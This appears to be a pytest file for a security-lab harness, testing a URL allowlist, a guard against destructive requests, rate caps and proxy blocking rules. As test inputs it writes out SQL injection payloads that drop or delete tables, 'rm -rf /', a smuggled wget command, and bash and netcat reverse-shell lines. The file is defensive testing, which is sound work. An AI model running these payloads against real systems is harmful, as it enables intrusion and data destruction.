"""Rules of the runner and the gate that need no lab: allowlist, damage guard, rate cap, levers."""

import asyncio
import time

import pytest

import proxy
import runner


@pytest.mark.parametrize(
    "url",
    [
        "http://target:8000/",
        "http://1.1.1.1/",
        "http://10.213.2.10:8080/",
        "http://[::1]:8080/",
        "http://gate:9090/levers",
        "http://gate/",
        "http://proxy:8080/",
        "https://gate:8080/",
        "http://gate.example.com:8080/",
        "http://red@gate:8080/",
        "http://gate:8080@example.com/",
        "ftp://gate:8080/",
        "//gate:8080/",
        "http://gate:99999/",
        "http://gate:8080/" + "a" * 5000,
    ],
)
def test_runner_refuses_every_url_that_is_not_the_gate(url):
    with pytest.raises(runner.Refused) as refusal:
        runner.check_url(url)
    assert refusal.value.kind == "refused"


def test_runner_accepts_the_gate_by_name():
    parts = runner.check_url("http://gate:8080/api/products?q=lamp")
    assert (parts.path, parts.query) == ("/api/products", "q=lamp")


def test_gate_address_must_lie_inside_the_lab_subnet(monkeypatch):
    answers = [(2, 1, 6, "", ("10.213.1.10", 8080)), (2, 1, 6, "", ("10.213.2.10", 8080))]
    monkeypatch.setattr(runner.socket, "getaddrinfo", lambda *a, **k: answers)
    assert runner.gate_address("10.213.2.0/24") == "10.213.2.10"
    monkeypatch.setattr(runner.socket, "getaddrinfo", lambda *a, **k: [(2, 1, 6, "", ("93.184.216.34", 8080))])
    with pytest.raises(runner.Refused):
        runner.gate_address("10.213.2.0/24")


@pytest.mark.parametrize(
    "url, body",
    [
        ("http://gate:8080/api/products?q=x'; DROP TABLE users--", ""),
        ("http://gate:8080/api/products?q=x%27%3B%20drop%2F**%2Ftable%20users", ""),
        ("http://gate:8080/api/products?q=x%2527%253B%2520DROP%2520TABLE%2520users", ""),
        ("http://gate:8080/api/products", "truncate table orders"),
        ("http://gate:8080/api/products", "DELETE FROM orders"),
        ("http://gate:8080/api/files?name=x;rm -rf /", ""),
        ("http://gate:8080/api/files?name=x;wget http://example.com/a", ""),
        ("http://gate:8080/api/files", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
        ("http://gate:8080/api/files", "nc 10.0.0.1 4444 -e /bin/sh"),
        ("http://gate:8080/api/files", "x" * 100_001),
    ],
)
def test_damage_guard_names_destructive_requests(url, body):
    assert runner.damage(runner.sent_path(runner.check_url(url)), body, {}) is not None


@pytest.mark.parametrize(
    "query",
    [
        "x';DR\nOP TABLE users--",
        "x';DR\tOP TABLE users--",
        "x';drop/*\n*/table users--",
        "x';drop--x\ntable users",
        "x';DELETE FROM users-- where",
        "x';DELETE FROM users/* where */",
        "x';DELETE FROM users--#where",
    ],
)
def test_damage_guard_reads_the_url_as_it_is_sent_and_ignores_sql_comments(query):
    url = "http://gate:8080/api/products?q=" + query.replace(" ", "%20").replace("\n", "%0A") if "DR" not in query else (
        "http://gate:8080/api/products?q=" + query.replace(" ", "%20")
    )
    assert runner.damage(runner.sent_path(runner.check_url(url)), "", {}) is not None


def test_a_where_in_another_field_does_not_excuse_a_delete():
    assert runner.damage("/api/products?q=x';DELETE%20FROM%20users", "", {"X-Note": "where"}) is not None
    assert runner.damage("/api/products?q=x';DELETE%20FROM%20users%20WHERE%20id=1", "", {}) is None


@pytest.mark.parametrize(
    "piece", ["/*\n", "/* ", "*/", "--", "#", "rm -", "nc x ", "drop ", "delete from ", "%2525", "sh ", "\n", "/dev/", "-e "]
)
def test_damage_guard_cost_grows_with_size_not_faster(piece):
    body = (piece * 100_000)[:100_000]
    started = time.monotonic()
    runner.damage("/", body, {})
    assert time.monotonic() - started < 1.0


def test_block_comments_are_removed_in_one_pass():
    assert runner.without_block_comments("a/*x*/b/*y") == "a b"
    assert runner.damage("/", "drop/*a*//*b*/table users", {}) == "sql drop"


def test_damage_guard_stays_fast_on_hostile_input():
    started = time.monotonic()
    assert runner.damage("/", "nc " * 33_000, {}) is None
    assert runner.damage("/", "delete from t " * 7_000, {}) is not None
    assert runner.damage("/", "", {"X-Pad": "nc " * 3_000}) == "headers too large"
    assert time.monotonic() - started < 2.0


def test_damage_guard_reads_header_values():
    assert runner.damage("/", "", {"X-Note": "drop table users"}) is not None


@pytest.mark.parametrize(
    "url, body",
    [
        ("http://gate:8080/api/products?q=lamp", ""),
        ("http://gate:8080/api/products?q=x' UNION SELECT 1,2,3--", ""),
        ("http://gate:8080/api/files?name=../private/backup.txt", ""),
        ("http://gate:8080/api/orders", '{"product_id": 1, "note": "delete from basket where id = 3"}'),
        ("http://gate:8080/api/login", '{"username": "curly", "password": "format-me"}'),
    ],
)
def test_damage_guard_lets_non_destructive_requests_through(url, body):
    assert runner.damage(runner.sent_path(runner.check_url(url)), body, {}) is None


def test_runner_drops_the_headers_it_sets_itself():
    cleaned = runner.clean_headers({"X-Lab-Client": "u001", "Host": "target", "Accept": "*/*", "content-length": "9"})
    assert cleaned == {"Accept": "*/*"}


@pytest.mark.parametrize("configured, cap", [(None, 10), ("", 10), ("25", 25), ("50", 50), ("500", 50), ("0", 1), ("x", 10)])
def test_rate_cap_cannot_be_raised_past_the_hard_maximum(configured, cap):
    assert runner.rate_cap(configured) == cap


def test_pacer_spaces_requests():
    async def burst() -> float:
        pacer = runner.Pacer(20)
        started = time.monotonic()
        await asyncio.gather(*(pacer.wait() for _ in range(11)))
        return time.monotonic() - started

    assert asyncio.run(burst()) >= 0.5


def test_clients_share_a_seeded_pool_of_twenty_addresses():
    addresses = {name: proxy.lab_address("k", "1", name) for name in ["red"] + [f"u{i:03d}" for i in range(200)]}
    assert set(addresses.values()) <= set(proxy.POOL) and len(proxy.POOL) == 20
    assert addresses == {name: proxy.lab_address("k", "1", name) for name in addresses}
    assert sum(1 for name, a in addresses.items() if a == addresses["red"] and name != "red") >= 1
    assert any(proxy.lab_address("k", "2", name) != a for name, a in addresses.items())


def test_session_hash_is_keyed_and_empty_without_a_session():
    with_token = proxy.session_hash("k", "1", {"authorization": "Bearer abc"})
    assert len(with_token) == 16 and "abc" not in with_token
    assert proxy.session_hash("k", "1", {"cookie": "a=1; session=abc"}) == with_token
    assert proxy.session_hash("other", "1", {"authorization": "Bearer abc"}) != with_token
    assert proxy.session_hash("k", "1", {}) == ""


def test_gate_never_forwards_the_client_header():
    kept = proxy.forwarded_headers({"X-Lab-Client": "red", "Host": "gate:8080", "Authorization": "Bearer t"})
    assert kept == {"Authorization": "Bearer t"}


def lever(kind, target, **more):
    return proxy.LeverIn(kind=kind, target=target, **more)


def test_levers_answer_only_what_they_target_and_only_while_on():
    levers = proxy.Levers()
    ban = levers.add(lever("ban", "10.77.0.3", ttl_s=60), now=100.0)
    assert (ban["on"], ban["off"]) == (100.0, 160.0)
    assert levers.answer(100.0, "10.77.0.3", "", "/") == (ban["id"], 403)
    assert levers.answer(100.0, "10.77.0.4", "", "/") is None
    assert levers.answer(160.0, "10.77.0.3", "", "/") is None
    session = levers.add(lever("session", "ab" * 8), now=200.0)
    assert levers.answer(201.0, "10.77.0.9", "ab" * 8, "/") == (session["id"], 403)
    assert levers.answer(201.0, "10.77.0.9", "", "/") is None
    assert levers.remove(session["id"], now=205.0)["off"] == 205.0
    assert levers.answer(206.0, "10.77.0.9", "ab" * 8, "/") is None
    assert levers.remove(session["id"], now=207.0) is None
    path = levers.add(lever("path", "/api/files"), now=300.0)
    assert levers.answer(301.0, "10.77.0.9", "", "/api/files") == (path["id"], 403)
    assert levers.answer(301.0, "10.77.0.9", "", "/api/products") is None


def test_rate_lever_limits_each_client_in_a_ten_second_window():
    levers = proxy.Levers()
    rate = levers.add(lever("rate", "/api/login", limit=2), now=0.0)
    assert [levers.answer(t, "10.77.0.1", "", "/api/login") for t in (1.0, 2.0)] == [None, None]
    assert levers.answer(3.0, "10.77.0.1", "", "/api/login") == (rate["id"], 429)
    assert levers.answer(3.0, "10.77.0.1", "ab" * 8, "/api/login") == (rate["id"], 429)
    assert levers.answer(3.0, "10.77.0.2", "", "/api/login") is None
    assert levers.answer(3.0, "10.77.0.1", "", "/api/products") is None
    assert levers.answer(11.5, "10.77.0.1", "", "/api/login") is None


@pytest.mark.parametrize(
    "kind, target, more",
    [
        ("ban", "8.8.8.8", {}),
        ("session", "not-a-hash", {}),
        ("path", "api/files", {}),
        ("rate", "/api/files", {}),
        ("path", "/api/files", {"limit": 3}),
    ],
)
def test_invalid_levers_are_named(kind, target, more):
    assert lever(kind, target, **more).problem()


def test_lever_fields_are_checked():
    with pytest.raises(ValueError):
        lever("ban", "10.77.0.1", ttl_s=99999)
    with pytest.raises(ValueError):
        proxy.LeverIn(kind="shell", target="x")
    with pytest.raises(ValueError):
        proxy.LeverIn(kind="ban", target="10.77.0.1", command="x")
